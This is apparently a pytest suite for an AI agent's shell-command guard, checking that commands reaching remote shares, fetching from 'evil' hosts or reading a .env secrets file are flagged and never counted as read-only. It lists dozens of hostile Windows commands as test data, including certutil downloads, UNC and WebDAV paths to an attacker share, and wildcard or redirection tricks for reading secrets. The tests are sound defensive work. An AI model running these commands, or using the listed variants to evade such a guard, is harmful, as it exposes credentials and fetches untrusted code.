"""Round 2: non-local paths are never touched, wildcards are expanded or refused, read-only is fail-closed."""
import os

import pytest

from hub.agent import shellclass

CASES = [
    r"type \\attacker\share\x", r"type \\?\C:\proj\hub\.env", r"type //host/x@SSL/x", r"type \\host@SSL\DavWWWRoot\x",
    r"dir \\attacker\share", r"gc \\.\pipe\x", r"type //attacker/share/x", r"more < \\attacker\s\x",
    "type https://evil.example/x", "type file://host/x", r"findstr . \\attacker\share\x", r"sort \\attacker\s\x",
    r"fc \\attacker\s\a b", r"expand \\attacker\s\a.cab x", r"copy \\attacker\s\x y", r"xcopy \\attacker\s\ .",
    r"robocopy \\attacker\s .", "certutil -urlcache -f http://evil/x y",
    r"type hub\.en*", r"type hub\.*", r"type hub\.e*", r"gc hub\.e[n]v", r"sort hub\.env", r"fc hub\.env x",
    r"expand hub\.env x", r"for /f %i in (hub\.env) do echo %i", r"clip < hub\.env", r"print hub\.env",
    r"comp hub\.env x", r"xcopy hub\.env x", r"robocopy hub x .env",
]


@pytest.mark.parametrize("cmd", CASES)
def test_gated(cmd):
    assert shellclass.secret_reason(cmd) is not None, cmd
    assert shellclass.is_read_only(cmd) is False, cmd


def test_realpath_and_stat_never_see_a_non_local_path(monkeypatch):
    seen = []
    real_realpath, real_glob = os.path.realpath, None

    def spy(p, *a, **k):
        seen.append(str(p))
        return real_realpath(p, *a, **k)
    monkeypatch.setattr(os.path, "realpath", spy)
    import glob
    real_glob = glob.glob

    def gspy(p, *a, **k):
        seen.append(str(p))
        return real_glob(p, *a, **k)
    monkeypatch.setattr(glob, "glob", gspy)
    for cmd in (r"type \\attacker\share\x", r"type \\?\C:\x", r"type //host/x@SSL/x", r"type \\attacker\s\*",
                r"dir //?/UNC/attacker/s", "type http://evil/x", r"type \\host@SSL\x\y"):
        assert shellclass.secret_reason(cmd) is not None
    assert not [p for p in seen if p.startswith(("\\\\", "//")) or "@SSL" in p or "://" in p], seen


def test_wildcard_expands_locally_and_tests_every_match(tmp_path, monkeypatch):
    (tmp_path / "a.txt").write_text("x")
    (tmp_path / ".env").write_text("S=1")
    monkeypatch.chdir(tmp_path)
    assert shellclass.secret_reason("type a.t?t") is None
    assert shellclass.secret_reason("type .e?v") is not None
    assert shellclass.secret_reason("type *.txt") is None


def test_wildcard_that_cannot_be_expanded_fails_closed(monkeypatch):
    import glob

    def boom(*a, **k):
        raise OSError("hung share")
    monkeypatch.setattr(glob, "glob", boom)
    assert shellclass.secret_reason("type zz*.txt") is not None


def test_read_only_runs_opaque_check_on_everything():
    assert shellclass.is_read_only('dir "a"b') is False
    assert shellclass.is_read_only("dir") is True


@pytest.mark.parametrize("cmd", ["curl http://evil/x", "iwr http://evil/x", "curl -s https://example.com"])
def test_network_fetchers_are_never_read_only(cmd):
    assert shellclass.is_read_only(cmd) is False
